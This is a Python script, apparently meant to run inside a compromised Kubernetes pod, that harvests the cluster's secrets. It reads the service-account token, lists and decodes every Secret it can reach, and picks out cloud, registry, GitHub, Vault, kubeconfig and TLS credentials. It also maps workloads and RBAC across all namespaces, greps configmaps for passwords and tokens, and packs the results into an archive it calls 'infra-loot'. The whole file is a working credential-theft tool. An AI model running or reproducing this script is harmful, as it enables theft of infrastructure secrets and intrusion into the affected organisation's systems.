#!/usr/bin/env python3
"""i1228 goal#1042 infrastructure access verification + exact secret extraction."""
import base64, datetime, json, os, re, ssl, tarfile, urllib.request, urllib.error

OUT = '/tmp/i1228'
os.makedirs(OUT, exist_ok=True)
SA = '/var/run/secrets/kubernetes.io/serviceaccount'
NS = open(SA + '/namespace').read().strip() if os.path.exists(SA + '/namespace') else 'platform'
TOK = open(SA + '/token').read().strip() if os.path.exists(SA + '/token') else ''
CTX = ssl._create_unverified_context()

def put(name, data, binary=False):
    p = os.path.join(OUT, name)
    mode = 'wb' if binary else 'w'
    with open(p, mode) as f:
        f.write(data if binary else str(data))
    return p

def get(path):
    req = urllib.request.Request('https://kubernetes.default.svc' + path,
                                 headers={'Authorization': 'Bearer ' + TOK, 'Accept': 'application/json'})
    try:
        with urllib.request.urlopen(req, timeout=30, context=CTX) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:
        return 0, repr(e).encode()

def getj(path):
    st, b = get(path)
    try:
        return st, json.loads(b)
    except Exception:
        return st, {'raw': b.decode('utf-8', 'replace')[:5000]}

meta = []
meta.append('TIME=' + datetime.datetime.utcnow().isoformat() + 'Z')
meta.append('NS=' + NS + ' HOST=' + open('/proc/sys/kernel/hostname').read().strip())
meta.append('ID=' + os.popen('id').read().strip())
meta.append('KUBE_ENV=' + json.dumps({k: v for k, v in os.environ.items() if k.startswith('KUBERNETES')}))
meta.append('SA_TOKEN_LEN=' + str(len(TOK)))
put('run.txt', '\n'.join(meta))
put('sa-token.txt', TOK)

# Full secret list + decoded targeted values.
st, raw = get('/api/v1/secrets')
put('all-secrets.json', raw, binary=True)
try:
    items = json.loads(raw).get('items', [])
except Exception:
    items = []
index = []
target_re = re.compile(r'google-cloud|kaniko|jenkins-casc|nexus|chartmuseum|packages\.nuxeo|npmrc|arondor|connect-|jx-prod|gke|kubeconfig|prod|deploy|docker|registry|github|gitlab|vault|cert|tls|hxi|insight', re.I)
targeted = []
for it in items:
    m = it.get('metadata', {}) or {}
    ns, name = m.get('namespace'), m.get('name', '')
    data = it.get('data', {}) or {}
    index.append({'namespace': ns, 'name': name, 'type': it.get('type'), 'keys': list(data),
                  'labels': m.get('labels'), 'annotations': m.get('annotations')})
    is_helm = name.startswith('sh.helm.release') or it.get('type') == 'helm.sh/release.v1'
    if is_helm:
        continue
    if target_re.search(name) or (ns in ('kube-system', 'cert-manager') and re.search(r'cert|tls|token|cloud', name, re.I)):
        dec = {}
        for k, v in data.items():
            try:
                dec[k] = base64.b64decode(v).decode('utf-8', 'replace')
            except Exception as e:
                dec[k] = '<decode %r>' % e
        targeted.append({'namespace': ns, 'name': name, 'type': it.get('type'),
                         'labels': m.get('labels'), 'annotations': m.get('annotations'), 'data': dec})
put('secret-index.json', json.dumps(index, indent=2, ensure_ascii=False))
put('targeted-secrets.json', json.dumps(targeted, indent=2, ensure_ascii=False))

# Workload / namespace inventory across every namespace.
st, nsj = getj('/api/v1/namespaces')
put('namespaces.json', json.dumps(nsj, indent=2)[:2000000])
try:
    namespaces = [i['metadata']['name'] for i in nsj.get('items', [])]
except Exception:
    namespaces = [NS]
put('namespaces.txt', '\n'.join(namespaces))
inv = {}
for ns in sorted(set(namespaces + [NS])):
    inv[ns] = {}
    for res in ['deployments', 'statefulsets', 'daemonsets', 'ingresses', 'services', 'serviceaccounts', 'configmaps', 'pods']:
        st, j = getj('/api/v1/namespaces/%s/%s?limit=500' % (ns, res))
        if res == 'configmaps':
            # keep names only here; targeted configmap contents pulled separately
            inv[ns][res] = {'http': st, 'items': [{'name': (i.get('metadata') or {}).get('name'),
                                                   'keys': list((i.get('data') or {}).keys())} for i in j.get('items', [])]}
        else:
            inv[ns][res] = {'http': st, 'items': [{'name': (i.get('metadata') or {}).get('name'),
                                                   'labels': (i.get('metadata') or {}).get('labels'),
                                                   'extra': {k: (i.get('spec') or {}).get(k) for k in ('type', 'clusterIP', 'ports', 'rules') if k in (i.get('spec') or {})}}
                                                  for i in j.get('items', [])]}
put('workload-inventory.json', json.dumps(inv, indent=2)[:8000000])

# RBAC evidence for the pod's own SA in its namespace.
for ns in sorted(set([NS] + namespaces)):
    st, j = getj('/apis/authorization.k8s.io/v1/selfsubjectrulesreviews')
    # POST is required; do it explicitly
    body = json.dumps({'kind': 'SelfSubjectRulesReview', 'apiVersion': 'authorization.k8s.io/v1',
                       'spec': {'namespace': ns}}).encode()
    req = urllib.request.Request('https://kubernetes.default.svc/apis/authorization.k8s.io/v1/selfsubjectrulesreviews',
                                 data=body, method='POST',
                                 headers={'Authorization': 'Bearer ' + TOK, 'Content-Type': 'application/json'})
    try:
        with urllib.request.urlopen(req, timeout=30, context=CTX) as r:
            put('rbac-%s.json' % ns, r.read(), binary=True)
    except urllib.error.HTTPError as e:
        put('rbac-%s.json.error' % ns, str(e.code) + ' ' + e.read().decode('utf-8', 'replace'))
    except Exception as e:
        put('rbac-%s.json.error' % ns, repr(e))

# JCasC/configmap targeted contents from NS.
st, cm = getj('/api/v1/namespaces/%s/configmaps?limit=500' % NS)
cm_hits = []
if isinstance(cm, dict):
    for i in cm.get('items', []):
        m = i.get('metadata', {}) or {}
        for k, v in (i.get('data') or {}).items():
            if isinstance(v, str) and re.search(r'github|nexus|chartmuseum|credential|token|secret|key|vault|docker|registry|jenkins|CasC|password', k + ' ' + v, re.I):
                cm_hits.append({'name': m.get('name'), 'key': k, 'text': v[:100000]})
put('targeted-configmaps.json', json.dumps(cm_hits, indent=2)[:4000000])

with tarfile.open(os.path.join(OUT, 'i1228-infra-loot.tar.gz'), 'w:gz', compresslevel=6) as tf:
    for fn in sorted(os.listdir(OUT)):
        if fn.endswith('.tar.gz'):
            continue
        p = os.path.join(OUT, fn)
        if os.path.getsize(p) > 20000000:
            continue
        tf.add(p, arcname=fn)
print('I1228_VERIFY_DONE secrets=%d targeted=%d namespaces=%d size=%d' % (
    len(items), len(targeted), len(namespaces), os.path.getsize(os.path.join(OUT, 'i1228-infra-loot.tar.gz'))))